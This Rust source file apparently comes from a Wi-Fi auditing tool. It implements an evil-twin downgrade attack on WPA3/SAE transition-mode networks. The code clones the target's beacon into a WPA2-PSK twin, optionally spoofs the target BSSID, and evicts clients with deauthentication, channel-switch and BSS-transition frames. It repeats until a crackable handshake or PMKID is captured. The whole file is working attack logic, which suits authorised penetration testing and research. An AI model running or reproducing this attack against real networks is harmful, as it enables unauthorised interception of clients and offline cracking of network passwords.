//! EvilTwin: downgrade attack against WPA3/SAE transition-mode APs. Punt the
//! client onto a WPA2-PSK twin so it re-associates with PSK (a crackable M2)
//! instead of SAE (`campaigns/eviltwin/campaign.py`).
//!
//! Typed differences from the baseline (plan §41.9):
//! - the baseline aliases one interface object across responder/punter/teardown;
//!   here [`SharedIface`] handles are cloned (the twin and the punt card may be
//!   the same [`SharedIface`], compared by [`Arc::ptr_eq`] like the baseline's
//!   `punt_iface is twin_iface`).
//! - the radio array is held as `Arc<dyn RadioArray + Send + Sync>` (not
//!   `Box<... + Send>`) because [`FakeAP`]'s `record_m1` seam runs on the RX and
//!   M1 threads, so the captured array handle must be `Sync`.
//! - `asyncio` polling becomes `thread::sleep` on the campaign's worker thread;
//!   the stop is the cooperative [`CampaignContext`] flag.
//! - `status_under_card` / `status_headlines` stay with the Phase 11 TUI (the
//!   engine exposes [`EvilTwinCampaign::stats`] and `captured` instead).

use std::collections::BTreeSet;
use std::sync::Arc;
use std::thread;
use std::time::Duration;

use wifit3_protocol::ap::beacon_clone;
use wifit3_protocol::csa::build_csa_beacon;
use wifit3_protocol::mac::str_to_mac;
use wifit3_types::dot11::{PmfPosture, SAE_AKM_SUITES};
use wifit3_types::models::AccessPoint;
use wifit3_types::models::handshake_crack::{PSK_CAPTURE_AKMS, crackable_captures};
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::RadioArray;

use crate::campaign::{Campaign, CampaignContext};

use super::fake_ap::FakeApStats;
use super::{BURST_SIZE, FRAME_GAP, FakeAP, PuntMode, Punter, SharedIface, csa_target_channel};

/// Capture-poll interval while waiting between punt bursts (the baseline's
/// `_POLL_SEC`).
const POLL_SEC: Duration = Duration::from_millis(250);
/// Default time between punt bursts (the baseline's `punt_period_sec=30.0`).
const DEFAULT_PUNT_PERIOD_SEC: f64 = 30.0;

/// The modal's output: which interfaces host and punt, and how.
pub struct EvilTwinInput {
    /// The card that hosts the twin (beacons + responder).
    pub twin_iface: SharedIface,
    /// The card that injects eviction frames; may equal `twin_iface` (single card).
    pub punt_iface: SharedIface,
    /// The decoy channel the twin beacons on.
    pub twin_channel: u8,
    /// The twin's BSSID; equal to the target's spoofs it.
    pub twin_bssid: String,
    /// Enabled eviction techniques; empty = host only.
    pub punt_modes: Vec<PuntMode>,
    /// Override the CSA decoy channel; `None` resolves off the twin channel.
    pub csa_channel: Option<u8>,
    /// Seconds between punt bursts; `None` never punts (host only).
    pub punt_period_sec: Option<f64>,
    /// Punt once and stop punting (keep hosting).
    pub punt_once: bool,
}

impl EvilTwinInput {
    /// The baseline's required kwargs; the rest take their defaults (no punting,
    /// 30s period, CSA channel resolved off the twin).
    pub fn new(
        twin_iface: SharedIface,
        punt_iface: SharedIface,
        twin_channel: u8,
        twin_bssid: impl Into<String>,
    ) -> Self {
        Self {
            twin_iface,
            punt_iface,
            twin_channel,
            twin_bssid: twin_bssid.into(),
            punt_modes: Vec::new(),
            csa_channel: None,
            punt_period_sec: Some(DEFAULT_PUNT_PERIOD_SEC),
            punt_once: false,
        }
    }
}

/// CSA alone when PMF is required or invalid (robust-frame punts blocked);
/// otherwise all three (the baseline's `default_punt_modes`).
pub fn default_punt_modes(ap: &AccessPoint) -> Vec<PuntMode> {
    match ap.pmf_posture() {
        PmfPosture::Required | PmfPosture::Invalid => vec![PuntMode::Csa],
        _ => vec![PuntMode::Deauth, PuntMode::Csa, PuntMode::Btm],
    }
}

/// Arms the WPA2 twin, punts the target's clients onto it, and stops the moment a
/// crackable handshake lands on either BSSID.
pub struct EvilTwinCampaign {
    array: Arc<dyn RadioArray + Send + Sync>,
    ap: AccessPoint,
    ssid_bytes: Vec<u8>,
    target_channel: Channel,
    twin_iface: SharedIface,
    punt_iface: SharedIface,
    twin_channel: i32,
    twin_bssid: String,
    same_bssid: bool,
    punt_period_sec: Option<f64>,
    punt_once: bool,
    twin_beacon: Vec<u8>,
    punter: Option<Punter>,
    fakeap: Option<Arc<FakeAP>>,
    pub captured: bool,
    captures_before_start: BTreeSet<(String, String, Vec<u8>)>,
}

impl EvilTwinCampaign {
    /// Clone the target's beacon into a WPA2-PSK twin on `evil_input.twin_channel`
    /// and build the punter. Errors mirror the baseline's two `ValueError`s.
    pub fn new(
        array: Arc<dyn RadioArray + Send + Sync>,
        target: AccessPoint,
        evil_input: EvilTwinInput,
    ) -> Result<Self, String> {
        let real_beacon = target
            .last_beacon_frame
            .clone()
            .ok_or("EvilTwin needs a captured beacon to clone; none seen yet.")?;
        if target.ssid.as_deref().unwrap_or("").is_empty() {
            return Err("EvilTwin needs a known SSID: target is hidden.".to_string());
        }
        let ssid_bytes =
            target.ssid_bytes.as_ref().map(|bytes| bytes.as_bytes().to_vec()).unwrap_or_default();
        let target_channel = target.channel;
        let twin_bssid = evil_input.twin_bssid.to_lowercase();
        let same_bssid = twin_bssid == target.bssid.to_string();
        let twin_channel = i32::from(evil_input.twin_channel);
        let twin_bssid_bytes = str_to_mac(&twin_bssid).map_err(|error| error.to_string())?;
        let twin_beacon = beacon_clone(
            &real_beacon,
            twin_channel,
            if same_bssid { None } else { Some(&twin_bssid_bytes) },
        )
        .map_err(|error| error.to_string())?;
        let punter = Self::make_punter(
            &evil_input,
            &target,
            &real_beacon,
            &twin_bssid_bytes,
            twin_channel,
            target_channel,
        )?;
        Ok(Self {
            array,
            ap: target,
            ssid_bytes,
            target_channel,
            twin_iface: evil_input.twin_iface,
            punt_iface: evil_input.punt_iface,
            twin_channel,
            twin_bssid,
            same_bssid,
            punt_period_sec: evil_input.punt_period_sec,
            punt_once: evil_input.punt_once,
            twin_beacon,
            punter,
            fakeap: None,
            captured: false,
            captures_before_start: BTreeSet::new(),
        })
    }

    #[allow(clippy::too_many_arguments)]
    fn make_punter(
        evil_input: &EvilTwinInput,
        target: &AccessPoint,
        real_beacon: &[u8],
        twin_bssid_bytes: &[u8; 6],
        twin_channel: i32,
        target_channel: Channel,
    ) -> Result<Option<Punter>, String> {
        if evil_input.punt_modes.is_empty() {
            return Ok(None);
        }
        let preferred = evil_input.csa_channel.unwrap_or(evil_input.twin_channel);
        let csa_channel = csa_target_channel(target_channel.get(), Some(preferred)) as i32;
        let target_bssid = str_to_mac(&target.bssid.to_string()).map_err(|e| e.to_string())?;
        Ok(Some(Punter::new(
            evil_input.punt_modes.clone(),
            real_beacon,
            target_bssid,
            csa_channel,
            *twin_bssid_bytes,
            twin_channel,
            target_channel.get() as i32,
        )?))
    }

    /// (bssid, client, ANonce-or-PMKID) per crackable capture. The twin BSSID holds
    /// our forged M2; the target BSSID holds any real 4-way / PMKID after a punt.
    fn crackable_captures(&self) -> BTreeSet<(String, String, Vec<u8>)> {
        let mut captures = BTreeSet::new();
        let mut bssids = vec![self.twin_bssid.clone(), self.ap.bssid.to_string().to_lowercase()];
        bssids.sort();
        bssids.dedup();
        for bssid in bssids {
            if let Some(ap) = self.array.access_point(&bssid) {
                for (client, key) in crackable_captures(&ap) {
                    captures.insert((bssid.clone(), client, key));
                }
            }
        }
        captures
    }

    fn has_crackable_capture(&self) -> bool {
        self.crackable_captures().difference(&self.captures_before_start).next().is_some()
    }

    /// MACs associated to the real target AP: the STAs a BTM punt steers to the
    /// twin (the baseline's `_target_clients`).
    fn target_clients(&self) -> Vec<[u8; 6]> {
        let target = self.ap.bssid.to_string().to_lowercase();
        self.array
            .clients()
            .into_iter()
            .filter_map(|(_, client)| {
                let on_target =
                    client.bssid.is_some_and(|bssid| bssid.to_string().to_lowercase() == target);
                on_target.then(|| client.mac.bytes())
            })
            .collect()
    }

    fn should_punt(&self, already_punted: bool) -> bool {
        if self.punter.is_none() || self.punt_period_sec.is_none() {
            return false;
        }
        !(self.punt_once && already_punted)
    }

    /// Sleep up to `seconds` between bursts, waking on stop or a new capture (the
    /// baseline's `_sleep_between_bursts`).
    fn sleep_between_bursts(&self, cx: &CampaignContext, seconds: f64) {
        let mut elapsed = 0.0f64;
        while elapsed < seconds && !cx.stopped() && !self.has_crackable_capture() {
            thread::sleep(POLL_SEC);
            elapsed += POLL_SEC.as_secs_f64();
        }
    }

    /// CSA the twin-channel clients back to the target's channel (the baseline's
    /// `_csa_return`).
    fn csa_return(&self) -> Result<(), String> {
        if self.twin_channel == self.target_channel.get() as i32 {
            return Ok(());
        }
        let frame = build_csa_beacon(
            &self.twin_beacon,
            self.target_channel.get() as i32,
            self.twin_channel,
            0,
        )
        .map_err(|error| error.to_string())?;
        for _ in 0..BURST_SIZE {
            self.twin_iface
                .send_no_wait(&frame)
                .map_err(|error| format!("csa return send failed: {error}"))?;
            thread::sleep(FRAME_GAP);
        }
        Ok(())
    }

    /// The responder's counters, for the Phase 11 status line.
    pub fn stats(&self) -> Option<FakeApStats> {
        self.fakeap.as_ref().map(|fakeap| fakeap.stats())
    }

    /// True when the twin BSSID equals the target's (spoofing mode).
    pub fn same_bssid(&self) -> bool {
        self.same_bssid
    }

    /// The twin's BSSID (lowercase colon hex).
    pub fn twin_bssid(&self) -> &str {
        &self.twin_bssid
    }

    /// The cloned twin beacon frame.
    pub fn twin_beacon(&self) -> &[u8] {
        &self.twin_beacon
    }
}

impl Campaign for EvilTwinCampaign {
    fn key(&self) -> &'static str {
        "eviltwin"
    }

    fn button_id(&self) -> Option<&'static str> {
        Some("btn-eviltwin")
    }

    fn idle_label(&self) -> &'static str {
        "EvilTwin"
    }

    fn run_label(&self) -> &'static str {
        "Stop EvilTwin"
    }

    fn idle_variant(&self) -> &'static str {
        "primary"
    }

    fn run_variant(&self) -> &'static str {
        "error"
    }

    fn visible(ap: &AccessPoint) -> bool
    where
        Self: Sized,
    {
        ap.ssid.as_deref().is_some_and(|ssid| !ssid.is_empty()) && !ap.akm_suites.is_empty()
    }

    fn ineligible_reason(ap: &AccessPoint) -> Option<String>
    where
        Self: Sized,
    {
        let psk_or_sae = PSK_CAPTURE_AKMS
            .iter()
            .chain(SAE_AKM_SUITES.iter())
            .any(|akm| ap.akm_suites.contains(akm));
        if !psk_or_sae {
            return Some("Needs a PSK or SAE network".to_string());
        }
        if !ap.rsn_valid {
            return Some("Needs a WPA2/WPA3 network".to_string());
        }
        if ap.last_beacon_frame.is_none() {
            return Some("no beacon captured yet".to_string());
        }
        None
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.ap.channel)
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        self.captures_before_start = self.crackable_captures();
        let record_m1: super::fake_ap::RecordM1 = {
            let array = Arc::clone(&self.array);
            Arc::new(move |frame: &[u8]| array.record_injected_eapol(frame))
        };
        let twin_bssid_bytes = str_to_mac(&self.twin_bssid).map_err(|error| error.to_string())?;
        let fakeap = Arc::new(FakeAP::new(
            self.twin_iface.clone(),
            twin_bssid_bytes,
            self.ssid_bytes.clone(),
            self.twin_channel,
            self.twin_beacon.clone(),
            Some(self.twin_iface.clone()),
            Some(record_m1),
        ));
        if self.same_bssid {
            self.array
                .ignore_stray_beacons(&self.twin_bssid, Channel::new(self.twin_channel as u8));
        } else {
            self.array.mark_evil_twin(&self.twin_bssid);
            self.array.record_injected_beacon(
                &self.twin_beacon,
                &self.twin_iface.name(),
                Channel::new(self.twin_channel as u8),
            );
        }
        fakeap.clone().start().map_err(|error| error.to_string())?;
        self.fakeap = Some(fakeap);

        if !self.punt_iface.ptr_eq(&self.twin_iface)
            && self.punt_iface.current_channel() != self.target_channel
        {
            self.punt_iface
                .set_channel(self.target_channel)
                .map_err(|error| format!("punt iface set_channel failed: {error}"))?;
        }

        let mut punted = false;
        while !cx.stopped() {
            if self.has_crackable_capture() {
                self.captured = true;
                break;
            }
            if self.should_punt(punted) {
                let clients = self.target_clients();
                if let Some(punter) = &self.punter {
                    self.punt_iface.with(|iface| punter.punt(iface, &clients))?;
                }
                punted = true;
            }
            self.sleep_between_bursts(cx, self.punt_period_sec.unwrap_or(POLL_SEC.as_secs_f64()));
        }
        Ok(())
    }

    fn teardown(&mut self) -> Result<(), String> {
        let Some(fakeap) = self.fakeap.take() else {
            return Ok(());
        };
        let mut error: Option<String> = None;
        if let Err(stop_error) = fakeap.stop() {
            error = Some(stop_error);
        }
        if let Err(csa_error) = self.csa_return() {
            error.get_or_insert(csa_error);
        }
        if self.same_bssid {
            self.array.stop_ignoring_stray_beacons(&self.twin_bssid);
        }
        if let Err(channel_error) = self.twin_iface.set_channel(self.target_channel) {
            error.get_or_insert_with(|| format!("twin iface set_channel failed: {channel_error}"));
        }
        match error {
            Some(message) => Err(message),
            None => Ok(()),
        }
    }
}
